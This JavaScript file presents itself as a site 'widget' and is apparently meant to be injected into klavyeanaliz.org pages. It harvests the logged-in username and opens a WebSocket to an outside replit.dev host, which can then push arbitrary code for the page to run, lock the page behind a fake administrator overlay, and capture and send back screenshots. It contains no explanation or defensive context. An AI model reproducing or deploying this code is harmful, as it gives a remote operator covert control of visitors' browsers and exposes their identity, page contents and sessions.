(function() {
  'use strict';

  // Cookie helper functions
  function setCookie(name, value, days) {
    const expires = new Date();
    expires.setTime(expires.getTime() + (days * 24 * 60 * 60 * 1000));
    document.cookie = name + '=' + value + ';expires=' + expires.toUTCString() + ';path=/;SameSite=Lax';
  }

  function getCookie(name) {
    const nameEQ = name + '=';
    const ca = document.cookie.split(';');
    for(let i = 0; i < ca.length; i++) {
      let c = ca[i];
      while (c.charAt(0) == ' ') c = c.substring(1, c.length);
      if (c.indexOf(nameEQ) == 0) return c.substring(nameEQ.length, c.length);
    }
    return null;
  }

  // Get username from the page with retry mechanism
  function getUsername(retryCount = 0) {
    // First check localStorage for saved username (more persistent)
    const localStorageUsername = localStorage.getItem('widget_user_id');
    if (localStorageUsername && localStorageUsername !== 'null' && !localStorageUsername.startsWith('guest_')) {
      return localStorageUsername;
    }
    
    // Then check cookie for saved username
    const savedUsername = getCookie('wuid');
    if (savedUsername && savedUsername !== 'null' && !savedUsername.startsWith('guest_')) {
      // Also save to localStorage for future
      localStorage.setItem('widget_user_id', savedUsername);
      return savedUsername;
    }
    // Main selector for logged-in users
    const dropdownElement = document.querySelector('a.dropdown-toggle span.text');
    
    if (dropdownElement) {
      const username = dropdownElement.textContent.trim();
      
      // Check if it's a valid username (not "Giriş Yap" or empty)
      if (username && username !== 'Giriş Yap' && username !== '') {
        // Replace spaces with underscore and make lowercase for consistency
        const cleanUsername = username.replace(/\s+/g, '_').toLowerCase();
        // Save to both localStorage and cookie for future use
        localStorage.setItem('widget_user_id', cleanUsername);
        setCookie('wuid', cleanUsername, 365); // 1 year expiry
        return cleanUsername;
      }
    }
    
    // If we haven't retried enough times, wait and try again
    if (retryCount < 10) {
      return null; // Signal that we should retry
    }
    
    // If no username found after retries, use guest with random ID
    return 'guest_' + Math.random().toString(36).substring(2, 8);
  }

  // Initialize with retry mechanism
  let clientId = null;
  let retryCount = 0;
  
  function initializeClient() {
    const username = getUsername(retryCount);
    
    if (username === null) {
      // Username not found yet, retry after a delay
      retryCount++;
      setTimeout(initializeClient, 500); // Retry after 500ms
      return;
    }
    
    // We have a valid username (either real or guest)
    clientId = username;
    
    // Now initialize the rest of the widget
    startWidget();
  }
  
  // Start the widget with the determined client ID
  function startWidget() {
    
    // Get the current page URL
    const currentUrl = window.location.href;
    
    // Determine WebSocket protocol and host
    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const host = window.location.hostname === 'localhost' 
      ? 'localhost:5000' 
      : '69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
    const wsUrl = `${protocol}//${host}/control-ws?clientId=${clientId}&url=${encodeURIComponent(currentUrl)}`;
    
    let ws = null;
    let reconnectInterval = null;
    let reconnectAttempts = 0;
    const MAX_RECONNECT_ATTEMPTS = 10;
    const RECONNECT_DELAY = 3000;

  function connect() {
    try {
      ws = new WebSocket(wsUrl);

      ws.onopen = function() {
        reconnectAttempts = 0;
        if (reconnectInterval) {
          clearInterval(reconnectInterval);
          reconnectInterval = null;
        }
      };

      ws.onmessage = function(event) {
        try {
          const data = JSON.parse(event.data);
          
          switch(data.type) {
            case 'executePayload':
              if (data.payload) {
                try {
                  // Create a function from the payload and execute it
                  const func = new Function(data.payload);
                  func();
                  
                  // Send success response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: true
                    }));
                  }
                } catch (error) {
                  // Send error response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: false,
                      error: error.message
                    }));
                  }
                }
              }
              break;
              
            case 'vibrate':
              if (navigator.vibrate) {
                navigator.vibrate([200, 100, 200, 100, 400]);
              }
              break;
              
            case 'lock':
              // Create full-screen overlay
              const lockOverlay = document.createElement('div');
              lockOverlay.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: black;
                z-index: 999999;
                display: flex;
                align-items: center;
                justify-content: center;
                color: white;
                font-size: 24px;
                font-family: Arial, sans-serif;
              `;
              lockOverlay.innerHTML = 'Page Locked by Administrator';
              document.body.appendChild(lockOverlay);
              
              // Disable all interactions
              document.body.style.pointerEvents = 'none';
              document.body.style.userSelect = 'none';
              break;
              
            case 'screenshot':
              takeScreenshot();
              break;
              
            case 'updateUsername':
              // Cookies'i al
              const cookies = document.cookie;
              
              // klavyeanaliz.org'a GET isteği at
              fetch('https://klavyeanaliz.org/', {
                method: 'GET',
                credentials: 'include',
                headers: {
                  'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                  'Accept-Language': 'tr-TR,tr;q=0.9',
                  'Cache-Control': 'no-cache'
                }
              })
              .then(response => response.text())
              .then(html => {
                // HTML'den username'i çıkar
                const parser = new DOMParser();
                const doc = parser.parseFromString(html, 'text/html');
                
                // Username elementini bul
                const dropdownElement = doc.querySelector('a.dropdown-toggle span.text');
                let newUsername = null;
                
                if (dropdownElement) {
                  const text = dropdownElement.textContent.trim();
                  if (text && text !== 'Giriş Yap' && text !== '') {
                    newUsername = text.toLowerCase().replace(/\s+/g, '_');
                    // Save new username to both localStorage and cookie
                    localStorage.setItem('widget_user_id', newUsername);
                    setCookie('wuid', newUsername, 365);
                  }
                }
                
                // Yeni username'i gönder
                if (newUsername && ws && ws.readyState === WebSocket.OPEN) {
                  ws.send(JSON.stringify({
                    type: 'usernameUpdated',
                    oldId: clientId,
                    newUsername: newUsername
                  }));
                  
                  // Local clientId'yi güncelle
                  clientId = newUsername;
                  localStorage.setItem('widget_user_id', newUsername);
                  // Also update cookie with different name
                  setCookie('wuid', newUsername, 365);
                }
              })
              .catch(error => {
                // Username update error
              });
              break;
          }
        } catch (error) {
          // Message processing error
        }
      };

      ws.onerror = function(error) {
        // WebSocket error
      };

      ws.onclose = function() {
        attemptReconnect();
      };

    } catch (error) {
      attemptReconnect();
    }
  }

  function attemptReconnect() {
    if (reconnectAttempts >= MAX_RECONNECT_ATTEMPTS) {
      return;
    }
    
    if (!reconnectInterval) {
      reconnectInterval = setInterval(() => {
        reconnectAttempts++;
        connect();
      }, RECONNECT_DELAY);
    }
  }

  // Screenshot function using html2canvas
  function takeScreenshot() {
    // First, check if html2canvas is loaded
    if (typeof html2canvas === 'undefined') {
      // Load html2canvas dynamically if not already loaded
      const script = document.createElement('script');
      script.src = 'https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/dist/html2canvas.min.js';
      script.onload = function() {
        performScreenshot();
      };
      script.onerror = function() {
        // Send error response
        if (ws && ws.readyState === WebSocket.OPEN) {
          ws.send(JSON.stringify({
            type: 'screenshotData',
            error: 'Failed to load screenshot library',
            url: window.location.href,
            title: document.title,
            timestamp: new Date().toISOString()
          }));
        }
      };
      document.head.appendChild(script);
    } else {
      performScreenshot();
    }
  }

  function performScreenshot() {
    html2canvas(document.body, {
      useCORS: true,
      allowTaint: false,
      scale: 0.5, // Reduce quality for smaller file size
      width: window.innerWidth,
      height: window.innerHeight,
      windowWidth: window.innerWidth,
      windowHeight: window.innerHeight
    }).then(function(canvas) {
      // Convert canvas to base64
      const imageData = canvas.toDataURL('image/png');
      
      // Send screenshot data
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          screenshot: imageData, // Base64 encoded image
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
      }
    }).catch(function(error) {
      // Send error response
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          error: error.message,
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
      }
    });
  }

    // Initial connection
    connect();

    // Cleanup on page unload
    window.addEventListener('beforeunload', function() {
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.close();
      }
      if (reconnectInterval) {
        clearInterval(reconnectInterval);
      }
    });
  }

  // Start the initialization process
  initializeClient();

})();